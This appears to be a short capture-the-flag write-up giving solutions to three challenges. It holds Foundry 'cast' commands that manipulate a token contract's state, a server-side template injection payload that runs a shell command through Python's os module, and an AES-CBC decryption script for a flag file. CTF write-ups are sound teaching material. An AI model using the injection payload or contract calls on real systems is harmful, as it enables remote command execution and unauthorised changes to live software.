# C2C-CTF-2026-Write-up

Challenge 1: TGE (Token Generation Event)

Exploit Script (Cast):


cast send <CONTRACT_ADDRESS> "enableTge(bool)" false --private-key <YOUR_KEY>
cast send <CONTRACT_ADDRESS> "upgrade(uint8)" 2 --private-key <YOUR_KEY>



Challenge 3: Corp Mail

Exploit Payload:
{{self.__init__.__globals__.__specs__['os'].modules['os'].popen('ls').read()}}


Challenge 4: Bunaken

Exploit Script (Python):


import hashlib
from Crypto.Cipher import AES

with open('flag.bin', 'rb') as f:
    data = f.read()

iv = data[:16]
ciphertext = data[16:]
key = hashlib.sha256(b'bunaken').digest()[:16] # AES-128

cipher = AES.new(key, AES.MODE_CBC, iv=iv)
decrypted = cipher.decrypt(ciphertext)
print(decrypted.decode(errors='ignore'))


